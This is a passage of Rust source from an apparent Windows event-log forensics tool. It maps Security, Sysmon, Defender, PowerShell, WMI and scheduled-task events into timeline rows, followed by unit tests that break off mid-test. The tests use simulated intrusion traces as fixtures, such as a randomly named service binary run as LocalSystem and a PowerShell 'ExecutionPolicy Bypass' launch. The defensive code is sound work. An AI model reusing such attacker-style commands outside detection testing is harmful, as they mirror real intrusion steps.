            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "WmiPrvSE.exe".to_string();
        }
        "evtx:4689" => {
            subject_username = domain_user(f.get("SubjectDomainName"), f.get("SubjectUserName"));
            processname = f.get("ProcessName").cloned().unwrap_or_default();
            pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            commandline = Some(format!("Process exited (status {})", f.get("Status").map(|s| s.as_str()).unwrap_or("?")));
        }
        "evtx:4608" => {
            processname = "Windows is starting up".to_string();
            commandline = Some("Boot: the Security audit subsystem started; every PID of the previous boot is gone".to_string());
            parentprocessname = "System".to_string();
        }
        "evtx:12" => {
            processname = "Operating system started".to_string();
            commandline = Some(match f.get("StartTime") {
                Some(t) if !t.is_empty() => format!("Boot: kernel started at {} (Kernel-General)", t),
                _ => "Boot: kernel started (Kernel-General)".to_string(),
            });
            parentprocessname = "System".to_string();
        }
        "evtx:4699" | "evtx:4700" | "evtx:4701" | "evtx:4702" => {
            subject_username = domain_user(f.get("SubjectDomainName"), f.get("SubjectUserName"));
            processname = f.get("TaskName").cloned().unwrap_or_default();
            let verb = match event_id {
                4699 => "deleted",
                4700 => "enabled",
                4701 => "disabled",
                _ => "updated",
            };
            let xml = first_nonempty(&f, &["TaskContentNew", "TaskContent"]);
            commandline = Some(match xml.and_then(|x| task_xml_command(x)) {
                Some(cmd) => format!("Scheduled task {}: {} -> {}", verb, processname, cmd),
                None => format!("Scheduled task {}: {}", verb, processname),
            });
            parentprocessname = "Task Scheduler".to_string();
        }
        "evtx:1102" | "evtx:104" => {
            subject_username = domain_user(f.get("SubjectDomainName"), f.get("SubjectUserName"));
            let channel = f.get("Channel").cloned().unwrap_or_else(|| "Security".to_string());
            processname = format!("{}.evtx", channel.replace('/', "%4"));
            commandline = Some(match f.get("BackupPath").filter(|b| !b.is_empty()) {
                Some(b) => format!("Event log cleared: {} (backup {})", channel, b),
                None => format!("Event log cleared: {}", channel),
            });
            parentprocessname = "wevtutil.exe / Clear-EventLog".to_string();
        }
        "evtx:7034" | "evtx:7036" => {
            processname = f.get("param1").cloned().unwrap_or_default();
            let p2 = f.get("param2").cloned().unwrap_or_default();
            commandline = Some(if event_id == 7034 {
                format!("Service terminated unexpectedly ({} time(s))", p2)
            } else {
                format!("Service entered the {} state", p2)
            });
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "services.exe".to_string();
        }
        "evtx:msi:1033" | "evtx:msi:1034" | "evtx:msi:11707" | "evtx:msi:11724" => {
            let d = data_lines(&f);
            let verb = if matches!(event_id, 1033 | 11707) { "installed" } else { "removed" };
            if matches!(event_id, 1033 | 1034) {
                processname = nth(&d, 0);
                commandline = Some(format!(
                    "MSI product {}: {} {} ({}) status {}",
                    verb,
                    nth(&d, 0),
                    nth(&d, 1),
                    nth(&d, 4),
                    nth(&d, 3)
                ));
            } else {
                let msg = nth(&d, 0);
                processname = msg
                    .strip_prefix("Product: ")
                    .and_then(|m| m.split(" -- ").next())
                    .unwrap_or(&msg)
                    .to_string();
                commandline = Some(msg);
            }
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "msiexec.exe".to_string();
        }
        "evtx:1000" => {
            let d = data_lines(&f);
            let app_path = nth(&d, 10);
            processname = if app_path.is_empty() { nth(&d, 0) } else { app_path };
            // The faulting process id is written in hex, usually without a 0x prefix
            let raw_pid = nth(&d, 8);
            let hex = raw_pid.trim();
            let hex = hex.strip_prefix("0x").or_else(|| hex.strip_prefix("0X")).unwrap_or(hex);
            pid = u32::from_str_radix(hex, 16).unwrap_or(0);
            commandline = Some(format!(
                "Application crash: {} {} faulting module {} exception {}",
                nth(&d, 0),
                nth(&d, 1),
                nth(&d, 3),
                nth(&d, 6)
            ));
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "WerFault.exe".to_string();
        }
        "evtx:1001" => {
            let d = data_lines(&f);
            processname = nth(&d, 5);
            commandline = Some(format!(
                "WER {}: {} {} module {} exception {}",
                nth(&d, 2),
                nth(&d, 5),
                nth(&d, 6),
                nth(&d, 8),
                nth(&d, 11)
            ));
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "WerFault.exe".to_string();
        }
        "evtx:powershell:4103" => {
            let ctx = kv_lines_spaced(&f.get("ContextInfo").cloned().unwrap_or_default());
            let command = ctx.get("Command Name").cloned().unwrap_or_default();
            let script = ctx.get("Script Name").cloned().unwrap_or_default();
            processname = if !script.is_empty() {
                script
            } else if !command.is_empty() {
                command.clone()
            } else {
                "PowerShell Module Logging".to_string()
            };
            let payload = f.get("Payload").cloned().unwrap_or_default();
            commandline = Some(if payload.trim().is_empty() { command } else { payload.trim().to_string() });
            subject_username = ctx.get("User").cloned().filter(|u| !u.is_empty()).or_else(|| security_user.clone()).unwrap_or_default();
            parentprocessname = ctx
                .get("Host Application")
                .and_then(|h| h.split_whitespace().next())
                .unwrap_or("powershell.exe")
                .to_string();
            pid = execution_pid;
        }
        "evtx:shell:9707" | "evtx:shell:9708" => {
            let cmd = f.get("Command").cloned().unwrap_or_default();
            processname = cmd.split_whitespace().next().unwrap_or("").trim_matches('"').to_string();
            commandline = Some(if event_id == 9707 { format!("Run command started: {}", cmd) } else { format!("Run command finished: {}", cmd) });
            pid = first_nonempty(&f, &["Pid", "PID", "ProcessId"]).map(|s| parse_pid(s)).unwrap_or(execution_pid);
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "explorer.exe".to_string();
        }
        a if a.starts_with("evtx:applocker:") => {
            processname = f.get("FilePath").cloned().unwrap_or_default();
            pid = f.get("TargetProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            subject_username = f.get("TargetUser").map(|s| resolve_sid(s)).unwrap_or_default();
            let verdict = match event_id {
                8002 | 8005 | 8020 => "allowed",
                8003 | 8006 | 8021 => "audit: would be blocked",
                _ => "blocked",
            };
            let rule = f.get("RuleName").cloned().unwrap_or_default();
            let mut said = if rule.is_empty() {
                format!("AppLocker {}: {}", verdict, processname)
            } else {
                format!("AppLocker {} by rule '{}': {}", verdict, rule, processname)
            };
            // `Fqbn` is who signed the file (publisher\product\file\version), `-` when it is
            // not signed. It says nothing of who started it: the event names no parent.
            if let Some(signer) = f.get("Fqbn").map(|s| s.trim()).filter(|s| !s.is_empty() && *s != "-") {
                said.push_str(&format!("; signed: {}", signer));
            }
            commandline = Some(said);
        }
        a if a.starts_with("evtx:defender:") => {
            let fx = |keys: &[&str]| first_nonempty(&f, keys).cloned().unwrap_or_default();
            processname = fx(&["Process Name", "ProcessName", "Process_Name"]);
            let threat = fx(&["Threat Name", "ThreatName", "Threat_Name"]);
            let path = fx(&["Path"]);
            let action = fx(&["Action Name", "ActionName", "Action_Name"]);
            let category = fx(&["Category Name", "CategoryName", "Category_Name"]);
            let mut text = match event_id {
                5007 => {
                    let (old, new) = (fx(&["Old Value", "OldValue"]), fx(&["New Value", "NewValue"]));
                    format!("Defender setting changed: {} -> {}", if old.is_empty() { "(none)" } else { &old }, if new.is_empty() { "(none)" } else { &new })
                }
                5001 => "Defender real-time protection disabled".to_string(),
                1008 | 1118 | 1119 => format!("Defender action failed: {}", threat),
                1117 | 1007 => format!("Defender action: {}", threat),
                _ => format!("Defender detection: {}", threat),
            };
            if !category.is_empty() {
                text.push_str(&format!(" [{}]", category));
            }
            if !path.is_empty() {
                text.push_str(&format!(" {}", path));
            }
            if !action.is_empty() {
                text.push_str(&format!(" -> {}", action));
            }
            commandline = Some(text);
            subject_username = fx(&["Detection User", "DetectionUser", "Detection_User"]);
            if subject_username.is_empty() {
                subject_username = security_user.clone().unwrap_or_default();
            }
            parentprocessname = "MsMpEng.exe".to_string();
        }
        "evtx:sysmon:5" => {
            processname = f.get("Image").cloned().unwrap_or_default();
            pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            meta = Some(Box::new(ProcMeta { guid: f.get("ProcessGuid").cloned().unwrap_or_default(), ..Default::default() }));
            subject_username = f.get("User").cloned().unwrap_or_default();
            commandline = Some("Process terminated".to_string());
        }
        "evtx:sysmon:6" => {
            processname = f.get("ImageLoaded").cloned().unwrap_or_default();
            commandline = Some(format!(
                "Driver loaded (signed: {}, {})",
                f.get("Signed").map(|s| s.as_str()).unwrap_or("?"),
                f.get("Signature").map(|s| s.as_str()).unwrap_or("")
            ));
            parentprocessname = "System".to_string();
            subject_username = security_user.clone().unwrap_or_default();
        }
        "evtx:sysmon:7" => {
            processname = f.get("ImageLoaded").cloned().unwrap_or_default();
            parentprocessname = f.get("Image").cloned().unwrap_or_default();
            pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            subject_username = f.get("User").cloned().unwrap_or_default();
            commandline = Some(format!(
                "Image loaded (signed: {}, {})",
                f.get("Signed").map(|s| s.as_str()).unwrap_or("?"),
                f.get("Signature").map(|s| s.as_str()).unwrap_or("")
            ));
        }
        "evtx:sysmon:11" => {
            processname = f.get("Image").cloned().unwrap_or_default();
            pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            subject_username = f.get("User").cloned().unwrap_or_default();
            commandline = Some(format!("File created: {}", f.get("TargetFilename").map(|s| s.as_str()).unwrap_or("")));
        }
        "evtx:taskscheduler:100" | "evtx:taskscheduler:102" | "evtx:taskscheduler:107" | "evtx:taskscheduler:108" | "evtx:taskscheduler:110" | "evtx:taskscheduler:142"
        | "evtx:taskscheduler:118" | "evtx:taskscheduler:119" | "evtx:taskscheduler:140" | "evtx:taskscheduler:141" => {
            processname = f.get("TaskName").cloned().unwrap_or_default();
            subject_username = first_nonempty(&f, &["UserContext", "UserName"]).cloned().unwrap_or_default();
            let what = match event_id {
                100 => "Task started",
                102 => "Task completed",
                107 => "Task triggered by schedule",
                108 => "Task triggered by event",
                118 => "Task triggered at system start",
                119 => "Task triggered at logon",
                110 => "Task run by a user",
                140 => "Task updated",
                142 => "Task disabled",
                _ => "Task deleted",
            };
            commandline = Some(format!("{}: {}", what, processname));
            parentprocessname = "Task Scheduler".to_string();
        }
        "evtx:taskscheduler:201" => {
            let task = f.get("TaskName").cloned().unwrap_or_default();
            processname = f.get("ActionName").cloned().unwrap_or_else(|| task.clone());
            commandline = Some(format!(
                "Task action completed: {} (result {})",
                task,
                f.get("ResultCode").map(|s| s.as_str()).unwrap_or("?")
            ));
            pid = f.get("EnginePID").map(|s| parse_pid(s)).unwrap_or(0);
            parentprocessname = "Task Scheduler".to_string();
        }
        "evtx:wmi:5857" => {
            processname = f.get("ProviderPath").cloned().unwrap_or_default();
            parentprocessname = f.get("HostProcess").cloned().unwrap_or_else(|| "wmiprvse.exe".to_string());
            pid = f.get("ProcessID").map(|s| parse_pid(s)).unwrap_or(0);
            commandline = Some(format!("WMI provider loaded: {}", f.get("ProviderName").map(|s| s.as_str()).unwrap_or("")));
            subject_username = security_user.clone().unwrap_or_default();
        }
        "evtx:wmi:5858" => {
            processname = "WMI query".to_string();
            commandline = Some(format!(
                "{} (result {})",
                f.get("Operation").map(|s| s.trim()).unwrap_or(""),
                f.get("ResultCode").map(|s| s.as_str()).unwrap_or("?")
            ));
            subject_username = f.get("User").cloned().unwrap_or_default();
            pid = f.get("ClientProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            parentprocessname = f.get("ClientMachine").cloned().unwrap_or_default();
        }
        "evtx:wmi:5859" | "evtx:wmi:5860" => {
            processname = first_nonempty(&f, &["Consumer", "CONSUMER"])
                .cloned()
                .unwrap_or_else(|| if event_id == 5860 { "WMI temporary consumer".to_string() } else { "WMI consumer".to_string() });
            let filter = first_nonempty(&f, &["ESS", "Query"]).cloned().unwrap_or_default();
            commandline = Some(format!(
                "{} in {}: {}",
                if event_id == 5859 { "Permanent consumer activated" } else { "Temporary consumer registered" },
                f.get("Namespace").map(|s| s.as_str()).unwrap_or("?"),
                filter.trim()
            ));
            subject_username = f.get("User").cloned().or_else(|| security_user.clone()).unwrap_or_default();
            pid = f.get("Processid").map(|s| parse_pid(s)).unwrap_or(0);
            parentprocessname = "WmiPrvSE.exe".to_string();
        }
        "evtx:bits:3" | "evtx:bits:4" => {
            processname = f.get("processPath").cloned().unwrap_or_else(|| "BITS job".to_string());
            pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            subject_username = first_nonempty(&f, &["jobOwner", "User"]).cloned().unwrap_or_default();
            commandline = Some(format!(
                "BITS job {}: {} ({})",
                if event_id == 3 { "created" } else { "completed" },
                f.get("jobTitle").map(|s| s.as_str()).unwrap_or(""),
                f.get("jobId").map(|s| s.as_str()).unwrap_or("")
            ));
            parentprocessname = "svchost.exe (BITS)".to_string();
        }
        "evtx:bits:59" | "evtx:bits:60" => {
            processname = f.get("name").cloned().unwrap_or_else(|| "BITS transfer".to_string());
            commandline = Some(format!(
                "BITS transfer {}: {} ({} bytes)",
                if event_id == 59 { "started" } else { "stopped" },
                f.get("url").map(|s| s.as_str()).unwrap_or(""),
                f.get("bytesTransferred").map(|s| s.as_str()).unwrap_or("?")
            ));
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "svchost.exe (BITS)".to_string();
        }
        "evtx:403" | "evtx:600" => {
            let text = f.get("Data").cloned().unwrap_or_default();
            let kv = kv_lines(&text);
            let host_app = kv.get("HostApplication").cloned().unwrap_or_default();
            processname = host_app.split_whitespace().next().unwrap_or("powershell.exe").trim_matches('"').to_string();
            commandline = Some(if event_id == 403 {
                format!("PowerShell engine stopped: {}", host_app)
            } else {
                format!("PowerShell provider {} started: {}", kv.get("ProviderName").map(|s| s.as_str()).unwrap_or("?"), host_app)
            });
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "powershell.exe".to_string();
            pid = execution_pid;
        }
        "evtx:powershell:4100" => {
            let ctx = kv_lines_spaced(f.get("ContextInfo").map(|s| s.as_str()).unwrap_or(""));
            let get = |k: &str| ctx.get(k).cloned().unwrap_or_default();
            processname = first_nonempty(&ctx, &["Script Name", "Command Name"]).cloned().unwrap_or_else(|| "PowerShell error".to_string());
            let message = f.get("Payload").cloned().unwrap_or_default();
            commandline = Some(format!("PowerShell error in {}: {}", get("Host Application"), message.lines().next().unwrap_or("").trim()));
            subject_username = get("User");
            parentprocessname = "powershell.exe".to_string();
            pid = execution_pid;
        }
        "evtx:powershell:53504" => {
            // "Windows PowerShell has started an IPC listening thread on process <pid> in AppDomain <name>"
            pid = f.get("param1").map(|s| parse_pid(s)).unwrap_or(execution_pid);
            processname = "powershell.exe".to_string();
            commandline = Some(format!("PowerShell started (IPC thread, AppDomain {})", f.get("param2").map(|s| s.as_str()).unwrap_or("?")));
            subject_username = security_user.clone().unwrap_or_default();
        }
        "evtx:4648" => {
            processname = f.get("ProcessName").cloned().unwrap_or_default();
            pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            subject_username = domain_user(f.get("SubjectDomainName"), f.get("SubjectUserName"));
            target_username = domain_user(f.get("TargetDomainName"), f.get("TargetUserName"));
            let server = f.get("TargetServerName").cloned().unwrap_or_default();
            let from = f.get("IpAddress").cloned().filter(|a| !matches!(a.as_str(), "" | "-")).map(|a| format!(", from {}", a)).unwrap_or_default();
            commandline = Some(format!("Logon with explicit credentials as {} to {}{}", target_username, if server.is_empty() { "?" } else { &server }, from));
        }
        "evtx:4611" => {
            processname = f.get("LogonProcessName").cloned().unwrap_or_default();
            subject_username = domain_user(f.get("SubjectDomainName"), f.get("SubjectUserName"));
            commandline = Some(format!("Logon process registered with LSA: {}", processname));
            parentprocessname = "lsass.exe".to_string();
        }
        "evtx:5145" => {
            // a file share is opened thousands of times a day: only the pipes that carry
            // remote execution are an execution artefact
            let pipe = f.get("RelativeTargetName").cloned().unwrap_or_default();
            let share = f.get("ShareName").cloned().unwrap_or_default();
            let what = remote_exec_pipe(&pipe)?;
            if !share.to_ascii_lowercase().ends_with("ipc$") {
                return None;
            }
            processname = pipe.clone();
            subject_username = domain_user(f.get("SubjectDomainName"), f.get("SubjectUserName"));
            commandline = Some(format!("Pipe {} opened over SMB from {}: {}", pipe, f.get("IpAddress").map(|s| s.as_str()).unwrap_or("?"), what));
            parentprocessname = "SMB".to_string();
        }
        "evtx:7000" | "evtx:7009" | "evtx:7031" | "evtx:7040" => {
            let p = |k: &str| f.get(k).cloned().unwrap_or_default();
            let (service, said) = match event_id {
                7000 => (p("param1"), format!("Service failed to start: {}", p("param2"))),
                7009 => (p("param2"), format!("Service did not answer the start request within {} ms", p("param1"))),
                7031 => (p("param1"), format!("Service terminated unexpectedly ({} time(s)); recovery action after {} ms: {}", p("param2"), p("param3"), p("param5"))),
                _ => {
                    // start types flip all day (BITS, updates): only a service taken out
                    // of, or put into, `disabled` says something
                    if !p("param2").contains("disabled") && !p("param3").contains("disabled") {
                        return None;
                    }
                    (p("param1"), format!("Service start type changed from {} to {}", p("param2"), p("param3")))
                }
            };
            processname = service;
            commandline = Some(said);
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "services.exe".to_string();
        }
        "evtx:1074" => {
            let d = data_lines(&f);
            // "C:\Windows\system32\winlogon.exe (HOSTNAME)", host, reason, code, type, [comment], user
            processname = nth(&d, 0).rsplit_once(" (").map(|(a, _)| a.to_string()).unwrap_or_else(|| nth(&d, 0));
            subject_username = d.last().cloned().unwrap_or_default();
            commandline = Some(format!("Shutdown asked ({}): {}", nth(&d, 4), nth(&d, 2)));
        }
        "evtx:msi:1040" | "evtx:msi:11708" => {
            let d = data_lines(&f);
            if event_id == 1040 {
                processname = nth(&d, 0);
                pid = parse_pid(&nth(&d, 1));
                commandline = Some(format!("MSI transaction begins: {} (client PID {})", nth(&d, 0), nth(&d, 1)));
            } else {
                processname = "msiexec.exe".to_string();
                commandline = Some(format!("MSI: {}", nth(&d, 0)));
            }
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "msiexec.exe".to_string();
        }
        "evtx:sidebyside:33" => {
            let d = data_lines(&f);
            processname = d.iter().find(|l| l.contains('\\') && !l.contains("processorArchitecture")).cloned().unwrap_or_default();
            commandline = Some(format!("Could not start (side-by-side): dependent assembly {} not found", nth(&d, 0)));
            subject_username = security_user.clone().unwrap_or_default();
        }
        "evtx:mssql:15457" => {
            let d = data_lines(&f);
            processname = "sqlservr.exe".to_string();
            commandline = Some(format!("SQL Server option '{}' changed from {} to {}", nth(&d, 0), nth(&d, 1), nth(&d, 2)));
            subject_username = security_user.clone().unwrap_or_default();
        }
        "evtx:pca:17" | "evtx:appexp:500" => {
            processname = f.get("ExePath").cloned().unwrap_or_default();
            pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            commandline = Some(if event_id == 17 {
                format!("Program Compatibility Assistant: {}", f.get("ResolverName").map(|s| s.as_str()).unwrap_or("?"))
            } else {
                format!("Compatibility fix applied: {}", f.get("FixName").map(|s| s.as_str()).unwrap_or("?"))
            });
            subject_username = security_user.clone().unwrap_or_default();
        }
        "evtx:print:316" | "evtx:print:808" => {
            if event_id == 808 {
                processname = f.get("PluginDllName").cloned().unwrap_or_default();
                commandline = Some(format!("The spooler could not load the plug-in (error {})", f.get("ErrorCode").map(|s| s.as_str()).unwrap_or("?")));
            } else {
                processname = f.get("Param1").cloned().unwrap_or_default();
                commandline = Some(format!("Printer driver added ({}): {}", f.get("Param2").map(|s| s.as_str()).unwrap_or(""), f.get("Param4").map(|s| s.as_str()).unwrap_or("")));
            }
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "spoolsv.exe".to_string();
        }
        "evtx:sysmon:8" | "evtx:sysmon:10" => {
            processname = f.get("SourceImage").cloned().unwrap_or_default();
            pid = f.get("SourceProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            subject_username = first_nonempty(&f, &["SourceUser", "User"]).cloned().unwrap_or_default();
            let target = f.get("TargetImage").map(|s| s.as_str()).unwrap_or("?");
            let target_pid = f.get("TargetProcessId").map(|s| s.as_str()).unwrap_or("?");
            commandline = Some(if event_id == 8 {
                format!("Thread started in another process: {} (PID {}), start address {} {}", target, target_pid, f.get("StartAddress").map(|s| s.as_str()).unwrap_or("?"), f.get("StartModule").map(|s| s.as_str()).unwrap_or(""))
            } else {
                format!("Process opened: {} (PID {}), access {}", target, target_pid, f.get("GrantedAccess").map(|s| s.as_str()).unwrap_or("?"))
            });
        }
        "evtx:sysmon:19" | "evtx:sysmon:20" | "evtx:sysmon:21" => {
            let g = |k: &str| f.get(k).map(|s| s.trim().trim_matches('"').replace("\\\\", "\\")).unwrap_or_default();
            subject_username = g("User");
            parentprocessname = "WMI".to_string();
            let op = g("Operation");
            match event_id {
                19 => {
                    processname = g("Name");
                    commandline = Some(format!("WMI event filter {}: {} in {}", op, g("Query"), g("EventNamespace")));
                }
                20 => {
                    // what the consumer runs is what gets executed
                    let runs = g("Destination");
                    processname = if g("Type").eq_ignore_ascii_case("Command Line") { runs.clone() } else { g("Name") };
                    commandline = Some(format!("WMI event consumer {} ({}): {} runs {}", op, g("Type"), g("Name"), g("Destination")));
                }
                _ => {
                    processname = g("Consumer");
                    commandline = Some(format!("WMI filter bound to consumer ({}): {} -> {}", op, g("Filter"), g("Consumer")));
                }
            }
        }
        a if a.starts_with("evtx:sysmon:") && matches!(event_id, 2 | 3 | 15 | 17 | 22 | 23 | 25..=29) => {
            processname = f.get("Image").cloned().unwrap_or_default();
            pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            subject_username = f.get("User").cloned().unwrap_or_default();
            let g = |k: &str| f.get(k).map(|s| s.as_str()).unwrap_or("");
            commandline = Some(match event_id {
                2 => format!("File creation time changed: {} from {} to {}", g("TargetFilename"), g("PreviousCreationUtcTime"), g("CreationUtcTime")),
                3 => format!(
                    "Network connection ({}, {}): {}:{} -> {}:{}{}",
                    g("Protocol"),
                    if g("Initiated") == "true" { "outbound" } else { "inbound" },
                    g("SourceIp"),
                    g("SourcePort"),
                    g("DestinationIp"),
                    g("DestinationPort"),
                    if g("DestinationHostname").is_empty() { String::new() } else { format!(" ({})", g("DestinationHostname")) }
                ),
                15 => format!("Named stream written: {} ({})", g("TargetFilename"), if g("Contents").is_empty() { g("Hash") } else { g("Contents") }),
                17 => format!("Pipe created: {}", g("PipeName")),
                22 => format!("DNS query: {} -> {}", g("QueryName"), g("QueryResults")),
                23 | 26 => format!("File deleted{}: {} ({})", if event_id == 23 { " and archived" } else { "" }, g("TargetFilename"), g("Hashes")),
                25 => format!("Process image tampered with: {}", g("Type")),
                27 => format!("Executable blocked from being written: {} ({})", g("TargetFilename"), g("Hashes")),
                28 => format!("File shredding blocked: {} ({})", g("TargetFilename"), g("Hashes")),
                _ => format!("Executable written: {} ({})", g("TargetFilename"), g("Hashes")),
            });
        }
        _ => {}
    }

    Some(Event {
        source_file: String::new(),
        timestamp,
        computer,
        artifact,
        event_id,
        pid,
        subject_username,
        target_username,
        processname,
        commandline,
        parentprocessname,
        meta,
    })
}

/// Translates the 4688 `MandatoryLabel` SID into the integrity level name Sysmon uses.
fn mandatory_label(sid: &str) -> String {
    match sid.trim() {
        "S-1-16-0" => "Untrusted",
        "S-1-16-4096" => "Low",
        "S-1-16-8192" => "Medium",
        "S-1-16-8448" => "Medium Plus",
        "S-1-16-12288" => "High",
        "S-1-16-16384" => "System",
        "S-1-16-20480" => "Protected",
        "" | "-" => "",
        other => other,
    }
    .to_string()
}

/// Translates the 4688 `TokenElevationType` message ids (%%1936 Default, %%1937 Full,
/// %%1938 Limited).
fn token_elevation(code: &str) -> String {
    match code.trim() {
        "%%1936" => "Default",
        "%%1937" => "Full",
        "%%1938" => "Limited",
        "" | "-" => "",
        other => other,
    }
    .to_string()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_newest_chunk_of_a_log_that_wrapped_is_found_by_its_record_numbers() {
        // a log of four chunks that wrapped: the newest records are in the second chunk, and
        // the last chunk was never written to
        let chunk = |first: u64, last: u64| {
            let mut c = vec![0u8; EVTX_CHUNK as usize];
            c[..8].copy_from_slice(b"ElfChnk\0");
            c[24..32].copy_from_slice(&first.to_le_bytes());
            c[32..40].copy_from_slice(&last.to_le_bytes());
            c
        };
        let mut log = vec![0u8; EVTX_FILE_HEADER as usize];
        log[..8].copy_from_slice(b"ElfFile\0");
        for (first, last) in [(301, 400), (401, 455), (101, 200), (1, u64::MAX)] {
            log.extend(chunk(first, last));
        }
        // a piece of a chunk at the end, as a log cut while it was copied has
        log.extend(&chunk(900, 999)[..1000]);
        let at = |n: u64| EVTX_FILE_HEADER + n * EVTX_CHUNK;
        assert_eq!(chunks_newest_first(&mut std::io::Cursor::new(&log)), vec![at(1), at(0), at(2)]);
        // not an event log, or one with no chunk: nothing
        assert!(chunks_newest_first(&mut std::io::Cursor::new(b"regf\0\0\0\0 and more".to_vec())).is_empty());
        assert!(chunks_newest_first(&mut std::io::Cursor::new(&log[..EVTX_FILE_HEADER as usize])).is_empty());
        // chunks that hold no record that can be read name no computer
        let path = std::env::temp_dir().join(format!("caarea_newest_{}.evtx", std::process::id()));
        std::fs::write(&path, &log).unwrap();
        assert!(newest_computers(&path, 100).is_empty());
        assert!(newest_computers(Path::new("/no/such/log.evtx"), 100).is_empty());
        let _ = std::fs::remove_file(&path);
    }

    fn system(provider: &str, id: u64, extra: &str) -> String {
        format!(
            r##""System":{{"Provider":{{"#attributes":{{"Name":"{}"}}}},"EventID":{},"TimeCreated":{{"#attributes":{{"SystemTime":"2016-09-21T03:41:02.560546Z"}}}},"Computer":"IE10Win7","Execution":{{"#attributes":{{"ProcessID":5544,"ThreadID":1}}}}{}}}"##,
            provider, id, extra
        )
    }

    #[test]
    fn test_4688_pid_and_domain() {
        let json = format!(
            r##"{{"Event":{{{},"EventData":{{"SubjectUserSid":"S-1-5-18","SubjectUserName":"IE10WIN7$","SubjectDomainName":"WORKGROUP","NewProcessId":"0x1e8","NewProcessName":"C:\\Windows\\duKhLYUX.exe","ProcessId":"0x1d0","CommandLine":"C:\\Windows\\duKhLYUX.exe -x","TargetUserName":"-","TargetDomainName":"-","ParentProcessName":"C:\\Windows\\System32\\services.exe"}}}}}}"##,
            system("Microsoft-Windows-Security-Auditing", 4688, "")
        );
        let e = extract_event(&json).expect("4688 must be extracted");
        assert_eq!(e.artifact, "evtx:4688");
        assert_eq!(e.subject_username, "WORKGROUP\\IE10WIN7$");
        assert_eq!(e.target_username, "");
        assert_eq!(e.pid, 0x1e8, "pid must come from NewProcessId, not ProcessId (creator)");
        assert_eq!(e.processname, "C:\\Windows\\duKhLYUX.exe");
        assert_eq!(e.commandline.as_deref(), Some("C:\\Windows\\duKhLYUX.exe -x"));
        assert_eq!(e.parentprocessname, "C:\\Windows\\System32\\services.exe");
        assert_eq!(e.timestamp, "2016-09-21T03:41:02.560546Z");
    }

    #[test]
    fn test_7045_account_name_and_qualified_event_id() {
        let json = r##"{"Event":{"System":{"Provider":{"#attributes":{"Name":"Service Control Manager"}},"EventID":{"#attributes":{"Qualifiers":16384},"#text":7045},"TimeCreated":{"#attributes":{"SystemTime":"2016-09-21T03:41:02.542968Z"}},"Computer":"IE10Win7","Security":{"#attributes":{"UserID":"S-1-5-18"}}},"EventData":{"ServiceName":"KgXItsbKgTJzdzwl","ImagePath":"%SYSTEMROOT%\\duKhLYUX.exe","ServiceType":"user mode service","StartType":"demand start","AccountName":"LocalSystem"}}}"##;
        let e = extract_event(json).unwrap();
        assert_eq!(e.event_id, 7045);
        // the installer is the user of the record, the account the service runs as is the target
        assert_eq!((e.subject_username.as_str(), e.target_username.as_str()), ("NT AUTHORITY\\SYSTEM", "LocalSystem"));
        assert_eq!(e.processname, "KgXItsbKgTJzdzwl");
        assert_eq!(e.commandline.as_deref(), Some("%SYSTEMROOT%\\duKhLYUX.exe"));
    }

    /// Rows no record names a user for have none: `SYSTEM` was a word of the parser.
    #[test]
    fn rows_without_user_evidence_have_no_user() {
        for (provider, id) in [("Microsoft-Windows-Security-Auditing", 4608), ("Microsoft-Windows-Kernel-General", 12), ("Microsoft-Windows-WMI-Activity", 5861)] {
            let json = format!(r##"{{"Event":{{{},"EventData":{{"CONSUMER":"x","PossibleCause":"y"}}}}}}"##, system(provider, id, ""));
            let e = extract_event(&json).unwrap_or_else(|| panic!("{} {}", provider, id));
            assert_eq!((e.subject_username.as_str(), e.target_username.as_str()), ("", ""), "{}", e.artifact);
        }
        // a 7045 without an account: the installer alone, and `StartType` nowhere
        let json = format!(r##"{{"Event":{{{},"EventData":{{"ServiceName":"upd","ImagePath":"C:\\upd.exe","StartType":"auto start"}}}}}}"##, system("Service Control Manager", 7045, r##","Security":{"#attributes":{"UserID":"S-1-5-21-1-2-3-1104"}}"##));
        let e = extract_event(&json).unwrap();
        assert_eq!((e.subject_username.as_str(), e.target_username.as_str()), ("S-1-5-21-1-2-3-1104", ""));
        assert!(!crate::timeline::event_csv(&e).contains("auto start"));
    }

    #[test]
    fn test_400_unnamed_data_elements() {
        let json = format!(
            r##"{{"Event":{{{},"EventData":{{"Data":["Available","None","\tNewEngineState=Available\n\tPreviousEngineState=None\n\n\tSequenceNumber=13\n\n\tHostName=ConsoleHost\n\tHostVersion=5.1.26100.9711\n\tHostId=cfa72b16\n\tHostApplication=powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\x\\run.ps1\n\tEngineVersion=5.1.26100.9711\n\tCommandLine="]}}}}}}"##,
            system("PowerShell", 400, "")
        );
        let e = extract_event(&json).unwrap();
        assert_eq!(e.artifact, "evtx:400");
        assert_eq!(e.processname, "PowerShell v5.1.26100.9711");
        assert_eq!(e.commandline.as_deref(), Some("powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\x\\run.ps1"));
        assert_eq!(e.pid, 5544);
        assert_eq!(e.parentprocessname, "powershell.exe");
    }

    #[test]
    fn test_sysmon_1_and_4104() {
        let sysmon = format!(
